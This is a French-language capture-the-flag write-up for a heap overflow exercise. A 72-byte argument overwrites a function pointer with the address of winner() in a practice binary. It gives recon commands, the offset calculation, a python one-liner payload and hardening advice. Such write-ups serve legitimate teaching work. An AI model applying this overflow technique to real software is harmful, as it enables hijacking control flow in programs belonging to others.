# ex10 — Heap/Struct Overflow → Function Pointer Hijack

## 🎯 Objectif
Afficher la ligne de réussite :
```
niveau réussi
```
en débordant un tampon de tas (`data`) pour écraser un pointeur de fonction adjacent (`fp`) avec l'adresse de `winner()`.

---

## 🔎 Reconnaissance

### Symboles
```bash
objdump -t ./bin
```
Principales conclusions :
```
08048464 g  F .text 00000014 winner
08048478 g  F .text 00000014 nowinner
```
Ainsi, `winner()` affiche **« niveau réussi »**.

### Indices provenant des chaînes
```bash
strings ./bin
```
Inclus :
```
level passed
level has not been passed
data is at %p, fp is at %p
```
Le programme divulgue les adresses du **tampon de données** et du **pointeur de fonction**.

---

## 🧪 Divulgation des adresses et calcul du décalage

Exécutez une fois avec n'importe quel argument court :
```bash
./bin AAAA
```
Exemple de sortie de l'exécution :
```
data is at 0x99fa008, fp is at 0x99fa050
level has not been passed     
```
Décalage :
```
OFFSET = fp - data = 0x99fa050 - 0x99fa008 = 0x48 = 72 octets
```

Interprétation : la disposition est effectivement la suivante :
```c
struct {
    char  data[0x48];  // 72 octets
    void (*fp)(void);  // pointeur de fonction
} *p = malloc(...);
strcpy(p->data, argv[1]);  // unsafe
p->fp();                   // appel via le pointeur
```

---

## 💥 Exploit

Nous passons un argv qui est :
- `A` * 72 octets (remplit `data`), puis
- l'adresse little-endian de `winner()` (`0x08048464`) pour écraser `fp`

Une seule ligne :
```bash
./bin $(python -c "print('A'*72 + '\x64\x84\x04\x08')")
```

Résultat :
```
data is at 0x908e008, fp is at 0x908e050
level passed
```

---

## ✅ Pourquoi cela fonctionne
- `strcpy` copie notre argument dans `data` sans **vérification des limites**.
- L'écriture de **72** octets atteint le champ `fp` adjacent.
- Le remplacement de `fp` par `0x08048464` (adresse de `winner`) fait que le `call *fp` suivant saute à `winner()`.
- `winner()` affiche le message de réussite.

---

## 🛡️ Correction / Renforcement
- Remplacer `strcpy` par **`strncpy`** (ou mieux `snprintf`), en validant la longueur de l'entrée :
```c
  strncpy(p->data, argv[1], sizeof(p->data) - 1);
  p->data[sizeof(p->data) - 1] = '\0';
```
- Initialisez `fp` à une valeur par défaut sûre et évitez de placer des pointeurs de fonction immédiatement après des tampons non limités dans le même objet.
- Compiler avec des indicateurs de renforcement :
```bash
  gcc -D_FORTIFY_SOURCE=2 -O2 -fstack-protector-strong -fPIE -pie       -Wl,-z,relro,-z,now -o bin fixed.c
  ```

---

## 🧾 Récapitulatif des commandes
```bash
strings ./bin
objdump -t ./bin | grep -E 'winner|nowinner'

# Détection des adresses et calcul de l'offset
./bin AAAA          # affiche : data is at 0x..., fp is at 0x...
# OFFSET = fp - data = 0x48 = 72

# Exploit final
./bin $(python -c "print('A'*72 + '\x64\x84\x04\x08')")
# -> level passed
```

**Statut :** ✅ Niveau réussi en écrasant fp avec winner() à 0x08048464 à l'aide d'un débordement de 72 octets.